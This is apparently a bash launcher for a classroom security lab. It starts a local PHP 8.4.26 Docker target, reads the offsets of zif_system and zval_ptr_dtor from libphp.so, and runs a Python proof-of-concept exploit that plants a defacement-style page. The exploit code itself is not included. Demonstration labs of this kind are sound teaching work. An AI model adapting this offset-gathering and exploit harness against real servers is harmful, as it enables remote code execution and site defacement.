#!/usr/bin/env bash
set -euo pipefail

skip_pause=false
open_browser=true
prepare_only=false
for argument in "$@"; do
  case "$argument" in
    --yes) skip_pause=true ;;
    --no-browser) open_browser=false ;;
    --prepare-only) prepare_only=true ;;
    *) echo "Usage: $0 [--yes] [--no-browser] [--prepare-only]" >&2; exit 2 ;;
  esac
done

lab_dir="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
cd "$lab_dir"

docker_cmd=()
if command -v docker >/dev/null 2>&1 && docker info >/dev/null 2>&1; then
  docker_cmd=(docker)
elif command -v docker.exe >/dev/null 2>&1; then
  docker_cmd=(docker.exe)
elif command -v cmd.exe >/dev/null 2>&1 && command -v wslpath >/dev/null 2>&1; then
  docker_windows_path=$(cmd.exe /c where docker.exe 2>/dev/null | tr -d '\r' | head -n 1 || true)
  docker_wsl_path=$(wslpath -u "$docker_windows_path" 2>/dev/null || true)
  if [[ -n "$docker_wsl_path" && -x "$docker_wsl_path" ]]; then
    docker_cmd=("$docker_wsl_path")
  else
    echo 'Docker CLI not found. Install Docker Engine or start Docker Desktop.' >&2
    exit 1
  fi
fi
if [[ ${#docker_cmd[@]} -eq 0 ]]; then
  echo 'Docker CLI not found. Install Docker Engine or start Docker Desktop.' >&2
  exit 1
fi

if [[ "$prepare_only" != true ]]; then
  "${docker_cmd[@]}" compose up -d
  MSYS_NO_PATHCONV=1 "${docker_cmd[@]}" exec php2shell-poc-target rm -f /u/p.php
elif ! "${docker_cmd[@]}" exec php2shell-poc-target php -r 'exit(PHP_VERSION === "8.4.26" ? 0 : 1);' >/dev/null 2>&1; then
  echo 'The PHP target is not running. Start it first with: docker compose up -d' >&2
  exit 1
fi
version=$("${docker_cmd[@]}" exec php2shell-poc-target php -r 'echo PHP_VERSION;')
if [[ "$version" != '8.4.26' ]]; then
  echo "Expected PHP 8.4.26, got $version" >&2
  exit 1
fi
echo 'SAHMSEC classroom lab'

symbol_text=$(MSYS_NO_PATHCONV=1 "${docker_cmd[@]}" exec php2shell-poc-target nm -n /usr/lib/apache2/modules/libphp.so)
zif_offset=$(awk '$2 == "t" && $3 == "zif_system" {print $1; exit}' <<<"$symbol_text")
dtor_offset=$(awk '$2 == "T" && $3 == "zval_ptr_dtor" {print $1; exit}' <<<"$symbol_text")
if [[ -z "$zif_offset" || -z "$dtor_offset" ]]; then
  echo 'Could not read the required PHP function offsets.' >&2
  exit 1
fi

if [[ "$prepare_only" != true ]]; then
  echo 'Open http://127.0.0.1:8088/status.php and leave it visible.'
  if [[ "$open_browser" == true ]] && command -v xdg-open >/dev/null 2>&1; then
    xdg-open http://127.0.0.1:8088/status.php >/dev/null 2>&1 &
  fi
  if [[ "$skip_pause" != true ]]; then
    read -r -p 'Press Enter when ready to run the PoC: '
  fi
fi

if [[ "$prepare_only" == true ]]; then
  echo "SAHMSEC Python PoC: $lab_dir/sahmsec_poc.py"
  echo 'No exploit request was sent. Review the file, then run:'
  printf 'python3 "%s/sahmsec_poc.py" --target 127.0.0.1 --zif-offset 0x%s --dtor-offset 0x%s\n' \
    "$lab_dir" "$zif_offset" "$dtor_offset"
  exit 0
fi

python3 "$lab_dir/sahmsec_poc.py" \
  --target 127.0.0.1 \
  --zif-offset "0x$zif_offset" \
  --dtor-offset "0x$dtor_offset"
echo 'Live result:'
echo 'Defacement-style page: http://127.0.0.1:8088/uploads/p.php'
echo 'The Live proof tab will open it on its next refresh.'
